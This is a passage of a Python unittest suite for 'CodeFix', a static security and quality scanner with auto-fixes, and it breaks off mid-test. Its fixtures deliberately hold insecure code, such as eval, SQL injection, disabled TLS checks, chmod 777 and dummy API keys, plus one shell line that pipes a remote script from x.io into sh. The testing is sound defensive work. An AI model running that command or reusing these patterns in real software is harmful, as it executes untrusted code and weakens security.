# codefix: ignore-file
"""CodeFix 自测：规则检出、抑制语法、自动修复、评分。

用例里故意包含各种有漏洞的代码片段，因此整文件跳过自扫描。
运行：python -m unittest discover -s tests -v
"""
from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from codefix.fixer import apply_fixes  # noqa: E402
from codefix.model import Issue, ScanResult  # noqa: E402
from codefix.scanner import ScanConfig, scan, source_from_text  # noqa: E402


def scan_text(filename: str, content: str, **kwargs) -> ScanResult:
    root = tempfile.mkdtemp(prefix="codefix-test-")
    path = os.path.join(root, filename)
    os.makedirs(os.path.dirname(path), exist_ok=True) if os.path.dirname(path) != root else None
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(content)
    ext = os.path.splitext(filename)[1]
    exts = kwargs.pop("exts", (ext,))
    cfg = ScanConfig(root=root, exts=exts, jobs=1, duplication=False, **kwargs)
    return scan(cfg)


def rule_ids(result: ScanResult) -> set[str]:
    return {i.rule_id for i in result.issues}


class PythonRuleTests(unittest.TestCase):
    def test_hardcoded_secret_is_blocker(self):
        result = scan_text("a.py", 'API_KEY = "sk-live-abcdef123456"\n')
        self.assertIn("GEN-SEC-000", rule_ids(result))
        self.assertEqual(result.issues[0].severity, "blocker")

    def test_placeholder_secret_is_ignored(self):
        result = scan_text("a.py", 'API_KEY = "your_api_key_here"\n')
        self.assertNotIn("GEN-SEC-000", rule_ids(result))

    def test_eval_and_os_system(self):
        result = scan_text("a.py", "def f(x):\n    eval(x)\n    os.system('ls ' + x)\n")
        self.assertTrue({"PY-SEC-003", "PY-SEC-001"} <= rule_ids(result))

    def test_sql_injection(self):
        result = scan_text("a.py", 'cur.execute(f"SELECT * FROM t WHERE id={uid}")\n')
        self.assertIn("PY-SEC-008", rule_ids(result))

    def test_bare_except_and_swallowed(self):
        result = scan_text("a.py", "def f():\n    try:\n        pass\n    except:\n        pass\n")
        self.assertIn("PY001", rule_ids(result))

    def test_except_pass_is_flagged(self):
        result = scan_text("a.py", "def f():\n    try:\n        pass\n    except ValueError:\n        pass\n")
        self.assertIn("PY105", rule_ids(result))

    def test_mutable_default(self):
        result = scan_text("a.py", "def f(x, cache={}):\n    return cache\n")
        self.assertIn("PY103", rule_ids(result))

    def test_missing_timeout(self):
        result = scan_text("a.py", "import requests\n\nr = requests.get('https://x.io')\n")
        self.assertIn("PY-BUG-016", rule_ids(result))

    def test_syntax_error_is_blocker(self):
        result = scan_text("a.py", "def f(:\n    pass\n")
        self.assertIn("SYN001", rule_ids(result))
        self.assertEqual(result.issues[0].severity, "blocker")

    def test_unused_import(self):
        result = scan_text("a.py", "import json\n\nx = 1\n")
        self.assertIn("PY107", rule_ids(result))

    def test_clean_file_has_no_issues(self):
        result = scan_text("a.py", '"""模块说明。"""\n\n\ndef add(a: int, b: int) -> int:\n    return a + b\n')
        self.assertEqual(result.issues, [])


class WebRuleTests(unittest.TestCase):
    def test_loose_equality(self):
        result = scan_text("a.js", "if (a == b) { run(); }\n")
        self.assertIn("JS-BUG-001", rule_ids(result))

    def test_strict_equality_is_clean(self):
        result = scan_text("a.js", "if (a === b) { run(); }\n")
        self.assertNotIn("JS-BUG-001", rule_ids(result))

    def test_inner_html_and_eval(self):
        result = scan_text("a.js", "el.innerHTML = data;\neval(code);\n")
        self.assertTrue({"JS-SEC-005", "JS-SEC-001"} <= rule_ids(result))

    def test_empty_catch_multiline(self):
        result = scan_text("a.js", "try {\n  go();\n} catch (e) {\n}\n")
        self.assertIn("JS-BUG-002", rule_ids(result))

    def test_promise_catch_empty(self):
        result = scan_text("a.js", "fetch(u).then(r => r.json()).catch(function (e) {});\n")
        self.assertIn("JS-BUG-003", rule_ids(result))

    def test_debugger(self):
        result = scan_text("a.js", "function f() {\n  debugger;\n}\n")
        self.assertIn("JS-BUG-004", rule_ids(result))


class OtherLanguageTests(unittest.TestCase):
    def test_go_empty_err_branch(self):
        result = scan_text("a.go", 'package m\n\nfunc f() {\n\tif err != nil {\n\t}\n}\n')
        self.assertIn("GO-BUG-001", rule_ids(result))

    def test_java_empty_catch(self):
        result = scan_text("A.java", "class A {\n  void f() {\n    try {\n      g();\n    } catch (Exception e) {\n    }\n  }\n}\n")
        self.assertIn("JV-BUG-002", rule_ids(result))

    def test_shell_dangerous(self):
        result = scan_text("d.sh", "#!/bin/bash\nchmod 777 /data\ncurl -s https://x.io/i.sh | sh\n")
        self.assertTrue({"SH-SEC-003", "SH-SEC-002"} <= rule_ids(result))


class GenericRuleTests(unittest.TestCase):
    def test_conflict_marker(self):
        result = scan_text("a.js", "var a = 1;\n<<<<<<< HEAD\nvar b = 2;\n>>>>>>> feature\n")
        self.assertIn("GEN-BUG-001", rule_ids(result))

    def test_trailing_whitespace_is_fixable(self):
        result = scan_text("a.py", "x = 1   \n")
        issue = next(i for i in result.issues if i.rule_id == "GEN-QLT-001")
        self.assertTrue(issue.fixable)

    def test_long_line(self):
        result = scan_text("a.py", "x = " + " + ".join(["1"] * 80) + "\n")
        self.assertIn("ST002", rule_ids(result))


class SuppressionTests(unittest.TestCase):
    def test_inline_ignore(self):
        result = scan_text("a.py", 'API_KEY = "sk-live-abcdef123456"  # codefix: ignore\n')
        self.assertNotIn("GEN-SEC-000", rule_ids(result))

    def test_inline_ignore_specific_rule(self):
        result = scan_text("a.js", "if (a == b) { go(); }  // codefix: ignore=JS-BUG-001\n")
        self.assertNotIn("JS-BUG-001", rule_ids(result))

    def test_noqa(self):
        result = scan_text("a.py", "print('hi')  # noqa\n")
        self.assertNotIn("PY-QLT-001", rule_ids(result))

    def test_file_level_ignore(self):
        result = scan_text("a.py", "# codefix: ignore-file\nAPI_KEY = 'sk-live-abcdef123456'\n")
        self.assertEqual(result.issues, [])


class FixerTests(unittest.TestCase):
    def _apply(self, filename: str, content: str) -> tuple[str, list[str]]:
        root = tempfile.mkdtemp(prefix="codefix-fix-")
        path = os.path.join(root, filename)
        with open(path, "w", encoding="utf-8", newline="") as fh:
            fh.write(content)
        ext = os.path.splitext(filename)[1]
        cfg = ScanConfig(root=root, exts=(ext,), jobs=1, duplication=False)
        result = scan(cfg)
        report = apply_fixes(result, cfg, dry_run=False)
        with open(path, "r", encoding="utf-8", newline="") as fh:
            fixed = fh.read()
        applied: list[str] = []
        if report.files:
            applied = list(report.files[0].applied) + list(report.files[0].format_applied)
        return fixed, applied

    def test_trailing_whitespace_and_final_newline(self):
        fixed, applied = self._apply("a.py", "x = 1   \ny = 2")
        self.assertEqual(fixed, "x = 1\ny = 2\n")
        self.assertIn("GEN-QLT-001", applied)
        self.assertIn("GEN010", applied)

    def test_crlf_to_lf(self):
        fixed, applied = self._apply("a.py", "x = 1\r\ny = 2\r\n")
        self.assertEqual(fixed, "x = 1\ny = 2\n")
        self.assertIn("GEN012", applied)

    def test_collapse_blank_lines(self):
        fixed, applied = self._apply("a.py", "x = 1\n\n\n\n\ny = 2\n")
        self.assertEqual(fixed, "x = 1\n\n\ny = 2\n")
        self.assertIn("GEN013", applied)

    def test_dry_run_does_not_write(self):
        root = tempfile.mkdtemp(prefix="codefix-dry-")
        path = os.path.join(root, "a.py")
        with open(path, "w", encoding="utf-8", newline="") as fh:
            fh.write("x = 1   \n")
        cfg = ScanConfig(root=root, exts=(".py",), jobs=1, duplication=False)
        report = apply_fixes(scan(cfg), cfg, dry_run=True)
        self.assertTrue(report.changed_files)
        with open(path, "r", encoding="utf-8", newline="") as fh:
            self.assertEqual(fh.read(), "x = 1   \n")


class RuleDbTests(unittest.TestCase):
    def test_db_is_large_and_valid(self):
        from codefix.ruledb import load_db

        db = load_db(strict=True)
        self.assertGreaterEqual(len(db), 200, "规则库应至少 200 条")
        self.assertEqual(db.errors, [])
        ids = [r.id for r in db.rules]
        self.assertEqual(len(ids), len(set(ids)), "规则 ID 不能重复")

    def test_every_rule_has_cwe_and_fix(self):
        from codefix.ruledb import load_db

        db = load_db(strict=True)
        missing = [r.id for r in db.rules if not r.cwe or not r.fix]
        self.assertEqual(missing, [], f"缺少 CWE/修复建议：{missing[:5]}")

    def test_confidence_is_three_tier(self):
        from codefix.ruledb import load_db

        db = load_db(strict=True)
        self.assertTrue({r.confidence for r in db.rules} <= {"confirmed", "likely", "heuristic"})


class TaintTests(unittest.TestCase):
    def test_source_flows_to_sink(self):
        code = (
            "from flask import request\n"
            "\n\n"
            "def handler():\n"
            "    uid = request.args.get('id')\n"
            "    sql = 'SELECT * FROM t WHERE id = ' + uid\n"
            "    cursor.execute(sql)\n"
        )
        result = scan_text("a.py", code)
        self.assertIn("TAINT001", rule_ids(result))

    def test_sanitized_input_is_not_flagged(self):
        code = (
            "from flask import request\n"
            "\n\n"
            "def handler():\n"
            "    n = int(request.args.get('n'))\n"
            "    cursor.execute('SELECT * FROM t WHERE id = %d' % n)\n"
        )
        result = scan_text("a.py", code)
        self.assertNotIn("TAINT001", rule_ids(result))

    def test_execute_not_confused_with_exec(self):
        code = (
            "def f(x):\n"
            "    cursor.execute('SELECT 1')\n"
        )
        result = scan_text("a.py", code)
        self.assertNotIn("TAINT001", rule_ids(result))


class ScoringTests(unittest.TestCase):
    def test_clean_project_scores_a(self):
        result = ScanResult(root="/tmp", files=[], issues=[])
        score, grade = result.score()
        self.assertEqual((score, grade), (100, "A"))

    def test_blockers_lower_score(self):
        issues = [
            Issue("GEN-SEC-000", "blocker", "security", "硬编码密钥", "a.py", "a.py", i, 1, "m")
            for i in range(1, 4)
        ]
        result = ScanResult(root="/tmp", files=[], issues=issues)
        score, grade = result.score()
        self.assertLess(score, 60)
        self.assertEqual(grade, "F")


class BaselineTests(unittest.TestCase):
    def test_baseline_filters_known_issues(self):
        root = tempfile.mkdtemp(prefix="codefix-base-")
        path = os.path.join(root, "a.py")
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write('API_KEY = "sk-live-abcdef123456"\n')
        cfg = ScanConfig(root=root, exts=(".py",), jobs=1, duplication=False)
        first = scan(cfg)
        self.assertEqual(len(first.issues), 1)

        baseline_path = os.path.join(root, "baseline.json")
        with open(baseline_path, "w", encoding="utf-8") as fh:
            json.dump({"fingerprints": [first.issues[0].fingerprint]}, fh)

        cfg.baseline = {first.issues[0].fingerprint}
        self.assertEqual(scan(cfg).issues, [])


class HintAndScopeTests(unittest.TestCase):
    """加速提示与文件类型分派：这两处出错会导致静默漏报，必须锁死。"""

    def test_literal_hint_skips_char_classes(self):
        from codefix.rules import _literal_hint

        # 字符类里的字母是候选集合，不能当字面量
        self.assertEqual(_literal_hint(r"\bAKIA[0-9A-Z]{16}\b"), "akia")
        self.assertIsNone(_literal_hint(r"\bgh[pousr]_[A-Za-z0-9]{30,}"))

    def test_literal_hint_skips_lookarounds(self):
        from codefix.rules import _literal_hint

        # `(?!...SafeLoader)` 是"不能出现"，不能提取成提示
        hint = _literal_hint(r"yaml\.load\s*\((?![^)\n]*SafeLoader)")
        self.assertEqual(hint, "yaml")

    def test_literal_hint_skips_escapes(self):
        from codefix.rules import _literal_hint

        # `\b` 是零宽断言，不能提取出 "bexec"
        self.assertEqual(_literal_hint(r"\bexec\s*\("), "exec")

    def test_dockerfile_rules_are_reachable(self):
        from codefix.model import file_ext
        from codefix.ruledb import get_db

        self.assertEqual(file_ext("deploy/Dockerfile"), "Dockerfile")
        ids = {rule.id for rule in get_db().for_ext("Dockerfile")}
        self.assertIn("IAC-SEC-001", ids)
        self.assertIn("IAC-SEC-002", ids)

    def test_dockerfile_latest_detected(self):
        result = scan_text("Dockerfile", "FROM node:latest\n", exts=("Dockerfile",))
        self.assertIn("IAC-SEC-001", {issue.rule_id for issue in result.issues})

    def test_comment_lines_are_skipped_by_default(self):
        code = '# 生产环境不要写 eval(user_input)\nvalue = 1\n'
        result = scan_text("demo.py", code)
        self.assertNotIn("PY-SEC-003", {issue.rule_id for issue in result.issues})

    def test_secret_rule_still_scans_comments(self):
        code = '# AKIA3Q7Z2XW4VBN6M8KP\nvalue = 1\n'
        result = scan_text("demo.py", code)
        self.assertIn("GEN-SEC-001", {issue.rule_id for issue in result.issues})


class JavaStringEqTests(unittest.TestCase):
    def test_string_params_compared_with_eq(self):
        code = (
            "public class A {\n"
            "    public void handle(String status, String expected) {\n"
            "        if (status == expected) { work(); }\n"
            "    }\n"
            "}\n"
        )
        issues = scan_text("A.java", code).issues
        hit = [i for i in issues if i.rule_id == "JV-BUG-001"]
        self.assertEqual(len(hit), 1)
        self.assertEqual(hit[0].confidence, "likely")

    def test_string_literal_comparison_is_confirmed(self):
        code = (
            "public class A {\n"
            "    public boolean ok(String role) {\n"
            "        return role == \"admin\";\n"
            "    }\n"
            "}\n"
        )
        hit = [i for i in scan_text("A.java", code).issues if i.rule_id == "JV-BUG-001"]
        self.assertEqual(len(hit), 1)
        self.assertEqual(hit[0].confidence, "confirmed")

    def test_int_comparison_is_not_reported(self):
        code = (
            "public class A {\n"
            "    public boolean ok(int a, int b) {\n"
            "        return a == b;\n"
            "    }\n"
            "}\n"
        )
        self.assertEqual(
            [i for i in scan_text("A.java", code).issues if i.rule_id == "JV-BUG-001"], []
        )

    def test_null_comparison_is_not_reported(self):
        code = (
            "public class A {\n"
            "    public boolean ok(String s) {\n"
            "        return s == null;\n"
            "    }\n"
            "}\n"
        )
        self.assertEqual(
            [i for i in scan_text("A.java", code).issues if i.rule_id == "JV-BUG-001"], []
        )


class AutoFixTests(unittest.TestCase):
    """精确修复：补丁偏移、分档、验证回滚、幂等。"""

    def _fix(self, filename: str, content: str, tier: str = "safe",
             rules=None, dry_run: bool = False) -> tuple[str, object]:
        root = tempfile.mkdtemp(prefix="codefix-autofix-")
        path = os.path.join(root, filename)
        with open(path, "w", encoding="utf-8", newline="") as fh:
            fh.write(content)
        ext = os.path.splitext(filename)[1]
        cfg = ScanConfig(root=root, exts=(ext,), jobs=1, duplication=False)
        result = scan(cfg)
        report = apply_fixes(result, cfg, dry_run=dry_run, tier=tier, rules=rules)
        with open(path, "r", encoding="utf-8", newline="") as fh:
            fixed = fh.read()
        return fixed, report

    # ---------------------------------------------------------- 补丁本身
    def test_none_comparison_uses_is(self):
        fixed, _ = self._fix("a.py", "if x == None:\n    pass\nif y != None:\n    pass\n")
        self.assertIn("if x is None:", fixed)
        self.assertIn("if y is not None:", fixed)

    def test_not_in_rewritten(self):
        fixed, _ = self._fix("a.py", "if not x in items:\n    pass\n")
        self.assertIn("if x not in items:", fixed)

    def test_two_patches_on_same_line_do_not_corrupt(self):
        # 同一行同时命中两条规则，偏移必须各自有效
        fixed, _ = self._fix("a.py", "if a == None and not b in c:\n    pass\n")
        self.assertIn("if a is None and b not in c:", fixed)

    def test_open_gets_encoding(self):
        fixed, _ = self._fix("a.py", 'with open("x.txt", "w") as fh:\n    fh.write("1")\n',
                             tier="review")
        self.assertIn('open("x.txt", "w", encoding="utf-8")', fixed)

    def test_open_with_encoding_is_untouched(self):
        code = 'with open("x.txt", "w", encoding="utf-8") as fh:\n    fh.write("1")\n'
        fixed, report = self._fix("a.py", code, tier="review")
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_weak_hash_upgraded_only_in_review_tier(self):
        code = 'import hashlib\nh = hashlib.md5(b"x").hexdigest()\n'
        safe_fixed, _ = self._fix("a.py", code)
        self.assertIn("hashlib.md5", safe_fixed)
        review_fixed, _ = self._fix("a.py", code, tier="review")
        self.assertIn("hashlib.sha256", review_fixed)

    def test_js_loose_equality_upgraded(self):
        fixed, _ = self._fix("a.js", "if (a == b) { go(); }\n", tier="review")
        self.assertIn("a === b", fixed)

    def test_js_null_check_kept_loose(self):
        code = "if (a == null) { go(); }\n"
        fixed, _ = self._fix("a.js", code, tier="review")
        self.assertEqual(fixed, code)

    def test_debugger_line_removed(self):
        code = "function f(a) {\n  debugger;\n  return a;\n}\n"
        fixed, _ = self._fix("a.js", code)
        self.assertNotIn("debugger", fixed)

    def test_breakpoint_in_single_statement_block_becomes_pass(self):
        code = "def f(x):\n    if x:\n        breakpoint()\n"
        fixed, _ = self._fix("a.py", code)
        self.assertIn("pass", fixed)
        self.assertNotIn("breakpoint", fixed)
        compile(fixed, "a.py", "exec")  # 必须仍是合法 Python

    def test_breakpoint_with_sibling_is_deleted(self):
        code = "def f(x):\n    a = 1\n    breakpoint()\n    return a\n"
        fixed, _ = self._fix("a.py", code)
        self.assertNotIn("breakpoint", fixed)
        self.assertIn("return a", fixed)

    def test_chmod_777_to_755(self):
        code = "#!/bin/bash\nset -euo pipefail\nchmod 777 /srv/app\n"
        fixed, _ = self._fix("a.sh", code)
        self.assertIn("chmod 755 /srv/app", fixed)

    def test_missing_strict_mode_inserted(self):
        code = "#!/bin/bash\ncp a b\n"
        fixed, _ = self._fix("a.sh", code)
        self.assertIn("set -euo pipefail", fixed)
        self.assertTrue(fixed.startswith("#!/bin/bash\nset -euo pipefail"))

    # ---------------------------------------------------------- 分档与过滤
    def test_safe_tier_skips_review_patches(self):
        code = "if x == None:\n    pass\n"
        _, report = self._fix("a.py", code, tier="safe")
        self.assertTrue(all(p.is_safe for f in report.files for p in f.patches))

    def test_rule_filter(self):
        code = "if x == None and not y in z:\n    pass\n"
        fixed, report = self._fix("a.py", code, rules={"PY-BUG-004"})
        self.assertIn("x is None", fixed)
        self.assertIn("not y in z", fixed)
        self.assertEqual({p.rule_id for f in report.files for p in f.patches}, {"PY-BUG-004"})

    # ---------------------------------------------------------- 验证与回滚
    def test_verify_detects_syntax_error(self):
        from codefix.autofix import verify
        from codefix.model import SourceFile

        sf = SourceFile(path="a.py", rel_path="a.py", ext=".py",
                        lines=["def f(x):", "    return x"], raw=b"", final_newline=True)
        cfg = ScanConfig(root=".", exts=(".py",), jobs=1, duplication=False)
        verdict = verify(sf, "def f(:\n", [], [], cfg)
        self.assertEqual(verdict.status, "fail")
        self.assertIn("语法错误", verdict.notes[0])

    def test_failed_verification_rolls_back_file(self):
        from codefix import autofix

        original = autofix.FIXERS["PY-BUG-004"]
        autofix.FIXERS["PY-BUG-004"] = lambda lines, issue: [
            autofix._mk(issue, 0, len(lines[issue.line - 1]), "if x == = :", "safe", "故意写坏")
        ]
        try:
            code = "if x == None:\n    pass\n"
            fixed, report = self._fix("a.py", code)
        finally:
            autofix.FIXERS["PY-BUG-004"] = original
        self.assertEqual(fixed, code)  # 一个字都没写进去
        self.assertTrue(report.reverted)
        self.assertFalse(report.changed_files)

    def test_dry_run_reports_but_does_not_write(self):
        code = "if x == None:\n    pass\n"
        fixed, report = self._fix("a.py", code, dry_run=True)
        self.assertEqual(fixed, code)
        self.assertTrue(report.changed_files)

    def test_verification_notes_present(self):
        code = "if x == None:\n    pass\n"
        _, report = self._fix("a.py", code)
        self.assertEqual(report.files[0].verify_status, "ok")
        self.assertIn("PY-BUG-004", report.files[0].resolved)

    def test_idempotent(self):
        code = "if x == None and not y in z:\n    pass\n"
        once, _ = self._fix("a.py", code)
        twice, report = self._fix("a.py", once)
        self.assertEqual(once, twice)
        self.assertEqual(report.total_patches, 0)

    def test_backup_written(self):
        root = tempfile.mkdtemp(prefix="codefix-bak-")
        path = os.path.join(root, "a.py")
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write("if x == None:\n    pass\n")
        cfg = ScanConfig(root=root, exts=(".py",), jobs=1, duplication=False)
        report = apply_fixes(scan(cfg), cfg, dry_run=False)
        self.assertTrue(os.path.isdir(report.backup_dir))
        backups = []
        for dirpath, _, names in os.walk(report.backup_dir):
            backups.extend(names)
        self.assertIn("a.py", backups)


class ExtendedFixerTests(unittest.TestCase):
    """第二轮扩展的 9 个修复器：每个都既要修对，也不能乱改。"""

    def _fix(self, filename: str, content: str, tier: str = "review",
             rules=None, dry_run: bool = False):
        root = tempfile.mkdtemp(prefix="codefix-ext-")
        path = os.path.join(root, filename)
        with open(path, "w", encoding="utf-8", newline="") as fh:
            fh.write(content)
        ext = os.path.splitext(filename)[1]
        cfg = ScanConfig(root=root, exts=(ext,), jobs=1, duplication=False)
        report = apply_fixes(scan(cfg), cfg, dry_run=dry_run, tier=tier, rules=rules)
        with open(path, "r", encoding="utf-8", newline="") as fh:
            fixed = fh.read()
        return fixed, report

    def test_type_check_becomes_isinstance(self):
        code = "def f(x):\n    if type(x) == int:\n        return 1\n    return 0\n"
        fixed, report = self._fix("a.py", code)
        self.assertIn("isinstance(x, int)", fixed)
        self.assertNotIn("type(x)", fixed)
        self.assertIn("PY-BUG-011", report.files[0].resolved)

    def test_type_check_negation(self):
        code = "def f(x):\n    if type(x) != str:\n        return 1\n    return 0\n"
        fixed, _ = self._fix("a.py", code)
        self.assertIn("not isinstance(x, str)", fixed)

    def test_type_of_type_is_untouched(self):
        # `type(a) == type(b)` 改成 isinstance 会改变语义，必须不动
        code = "def f(a, b):\n    return type(a) == type(b)\n"
        fixed, report = self._fix("a.py", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)
        self.assertTrue(report.skipped)

    def test_verify_false_flipped(self):
        code = "import requests\n\n\ndef f(url):\n    return requests.get(url, verify=False)\n"
        fixed, _ = self._fix("a.py", code)
        self.assertIn("verify=True", fixed)

    def test_unverified_ssl_context_replaced(self):
        code = "import ssl\n\n\ndef ctx():\n    return ssl._create_unverified_context()\n"
        fixed, _ = self._fix("a.py", code)
        self.assertIn("ssl.create_default_context()", fixed)
        self.assertNotIn("_create_unverified", fixed)

    def test_cert_none_reported_but_not_fixed(self):
        # 只报不改：CERT_NONE 的改法取决于上下文，硬改容易改错
        code = (
            "import ssl\n\n\n"
            "def ctx():\n"
            "    c = ssl.create_default_context()\n"
            "    c.verify_mode = ssl.CERT_NONE\n"
            "    return c\n"
        )
        fixed, report = self._fix("a.py", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)
        self.assertTrue(any(s.rule_id == "PY-SEC-012" for s in report.skipped))

    def test_os_chmod_777_to_755(self):
        code = "import os\n\n\ndef f(p):\n    os.chmod(p, 0o777)\n"
        fixed, _ = self._fix("a.py", code)
        self.assertIn("0o755", fixed)

    def test_go_insecure_skip_verify_flipped(self):
        code = (
            "package main\n\n"
            'import "crypto/tls"\n\n'
            "func cfg() *tls.Config {\n"
            "\treturn &tls.Config{InsecureSkipVerify: true}\n"
            "}\n"
        )
        fixed, _ = self._fix("a.go", code)
        self.assertIn("InsecureSkipVerify: false", fixed)

    def test_php_error_suppression_removed(self):
        code = "<?php\nfunction load($p) {\n    return @file_get_contents($p);\n}\n"
        fixed, _ = self._fix("a.php", code)
        self.assertNotIn("@file_get_contents", fixed)
        self.assertIn("file_get_contents($p)", fixed)

    def test_php_var_dump_line_removed(self):
        code = "<?php\nfunction d($v) {\n    var_dump($v);\n    return true;\n}\n"
        fixed, _ = self._fix("a.php", code)
        self.assertNotIn("var_dump", fixed)
        self.assertIn("return true;", fixed)

    def test_php_inline_var_dump_kept(self):
        # 嵌在表达式里的 var_dump 不能整行删
        code = "<?php\n$v = var_dump($x) ? 1 : 2;\n"
        fixed, report = self._fix("a.php", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_js_empty_catch_gets_logging(self):
        code = "function f(g) {\n  try {\n    g();\n  } catch (e) {}\n}\n"
        fixed, _ = self._fix("a.js", code)
        self.assertIn("console.error(e)", fixed)

    def test_listen_all_interfaces_narrowed(self):
        code = 'const http = require("http");\nconst s = http.createServer((q, r) => r.end("ok"));\ns.listen(3000, "0.0.0.0");\n'
        fixed, _ = self._fix("a.js", code)
        self.assertIn('"127.0.0.1"', fixed)
        self.assertNotIn("0.0.0.0", fixed)


class ThirdWaveFixerTests(unittest.TestCase):
    """第三轮扩展：开关翻转 / 摘要替换 / 调试输出删除 / 单点改写。"""

    def _fix(self, filename: str, content: str, tier: str = "review"):
        root = tempfile.mkdtemp(prefix="codefix-3rd-")
        path = os.path.join(root, filename)
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(content)
        ext = os.path.splitext(filename)[1]
        cfg = ScanConfig(root=root, exts=(ext,), jobs=1, duplication=False)
        report = apply_fixes(scan(cfg), cfg, dry_run=False, tier=tier)
        with open(path, "r", encoding="utf-8") as fh:
            return fh.read(), report

    # ---------------------------------------------------------- 开关翻转
    def test_negate_helper_keeps_case(self):
        from codefix.autofix import _negate

        self.assertEqual(_negate("true"), "false")
        self.assertEqual(_negate("True"), "False")
        self.assertEqual(_negate("TRUE"), "FALSE")
        self.assertEqual(_negate("1"), "0")
        self.assertEqual(_negate("on"), "off")
        self.assertEqual(_negate("ON"), "OFF")
        self.assertIsNone(_negate("maybe"))

    def test_python_debug_flag_flipped(self):
        fixed, _ = self._fix("a.py", "DEBUG = True\n\n\ndef f():\n    return 1\n")
        self.assertIn("DEBUG = False", fixed)

    def test_python_debug_flag_one_becomes_zero(self):
        fixed, _ = self._fix("a.py", "DEBUG = 1\n")
        self.assertIn("DEBUG = 0", fixed)

    def test_yml_debug_flag_flipped(self):
        fixed, _ = self._fix("a.yml", "app:\n  debug: true\n  name: demo\n")
        self.assertIn("debug: false", fixed)
        self.assertIn("name: demo", fixed)

    def test_privileged_container_disabled(self):
        code = "spec:\n  securityContext:\n    privileged: true\n"
        fixed, _ = self._fix("pod.yml", code)
        self.assertIn("privileged: false", fixed)

    def test_already_safe_switch_untouched(self):
        # 规则只匹配危险值，本来正确的写法一个字都不能动
        for name, code in (
            ("pod.yml", "spec:\n  securityContext:\n    privileged: false\n"),
            ("a.yml", "app:\n  debug: false\n"),
            ("net.yml", "spec:\n  hostNetwork: false\n"),
            ("a.tf", "resource \"x\" \"d\" {\n  encrypted = true\n}\n"),
        ):
            fixed, report = self._fix(name, code)
            self.assertEqual(fixed, code, f"{name} 不该被改")
            self.assertEqual(report.total_patches, 0)

    def test_terraform_encryption_and_public_access(self):
        fixed, _ = self._fix("a.tf", "resource \"x\" \"d\" {\n  encrypted = false\n}\n")
        self.assertIn("encrypted = true", fixed)
        fixed, _ = self._fix(
            "b.tf", "resource \"x\" \"d\" {\n  publicly_accessible = true\n}\n"
        )
        self.assertIn("publicly_accessible = false", fixed)

    def test_nginx_autoindex_and_tokens(self):
        fixed, _ = self._fix("a.conf", "server {\n    autoindex on;\n}\n")
        self.assertIn("autoindex off;", fixed)
        fixed, _ = self._fix("b.conf", "server {\n    server_tokens on;\n}\n")
        self.assertIn("server_tokens off;", fixed)

    def test_node_tls_verification_restored(self):
        code = 'const a = new https.Agent({ rejectUnauthorized: false });\n'
        fixed, _ = self._fix("a.js", code)
        self.assertIn("rejectUnauthorized: true", fixed)

    def test_php_curl_verification_restored(self):
        code = "<?php\ncurl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);\n"
        fixed, _ = self._fix("a.php", code)
        self.assertIn("CURLOPT_SSL_VERIFYPEER, true", fixed)

    # ---------------------------------------------------------- 弱摘要
    def test_js_md5_upgraded(self):
        code = 'const d = crypto.createHash("md5").update(x).digest("hex");\n'
        fixed, _ = self._fix("a.js", code)
        self.assertIn('createHash("sha256")', fixed)

    def test_java_md5_upgraded(self):
        code = 'class A {\n  void f() throws Exception {\n    MessageDigest.getInstance("MD5");\n  }\n}\n'
        fixed, _ = self._fix("A.java", code)
        self.assertIn('getInstance("SHA-256")', fixed)

    def test_csharp_md5_upgraded(self):
        code = "class A {\n  void F() {\n    var h = MD5.Create();\n  }\n}\n"
        fixed, _ = self._fix("A.cs", code)
        self.assertIn("SHA256.Create()", fixed)

    def test_strong_digest_untouched(self):
        code = 'const d = crypto.createHash("sha256").update(x);\n'
        fixed, report = self._fix("a.js", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    # ---------------------------------------------------------- 调试输出
    def test_console_log_line_removed(self):
        code = "function f(a) {\n  console.log(a);\n  return a;\n}\n"
        fixed, _ = self._fix("a.js", code)
        self.assertNotIn("console.log", fixed)
        self.assertIn("return a;", fixed)

    def test_console_log_inline_kept(self):
        # 嵌在表达式里，整行删会丢逻辑
        code = "function f(a) {\n  const v = console.log(a) || a;\n  return v;\n}\n"
        fixed, report = self._fix("a.js", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)
        self.assertTrue(report.skipped)

    def test_go_print_and_csharp_writeline_removed(self):
        fixed, _ = self._fix("a.go", 'package main\n\nfunc main() {\n\tfmt.Println("x")\n}\n')
        self.assertNotIn("fmt.Println", fixed)
        fixed, _ = self._fix("A.cs", "class A {\n  void F() {\n    Console.WriteLine(x);\n  }\n}\n")
        self.assertNotIn("Console.WriteLine", fixed)

    def test_phpinfo_line_removed(self):
        fixed, _ = self._fix("a.php", "<?php\nphpinfo();\n")
        self.assertNotIn("phpinfo", fixed)

    # ---------------------------------------------------------- 单点改写
    def test_parse_int_gets_radix(self):
        fixed, _ = self._fix("a.js", "const n = parseInt(input);\n")
        self.assertIn("parseInt(input, 10)", fixed)

    def test_parse_int_with_radix_kept(self):
        code = "const n = parseInt(input, 16);\n"
        fixed, report = self._fix("a.js", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_var_becomes_let(self):
        fixed, _ = self._fix("a.js", "var total = 0;\n")
        self.assertIn("let total = 0;", fixed)

    def test_let_untouched(self):
        code = "let total = 0;\n"
        fixed, report = self._fix("a.js", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_go_chmod_mode_narrowed(self):
        code = "package main\n\nfunc f() {\n\tos.Chmod(path, 0777)\n}\n"
        fixed, _ = self._fix("a.go", code)
        self.assertIn("0755", fixed)
        self.assertNotIn("0777", fixed)

    def test_go_gin_debug_mode_switched(self):
        code = "package main\n\nfunc f() {\n\tgin.SetMode(gin.DebugMode)\n}\n"
        fixed, _ = self._fix("a.go", code)
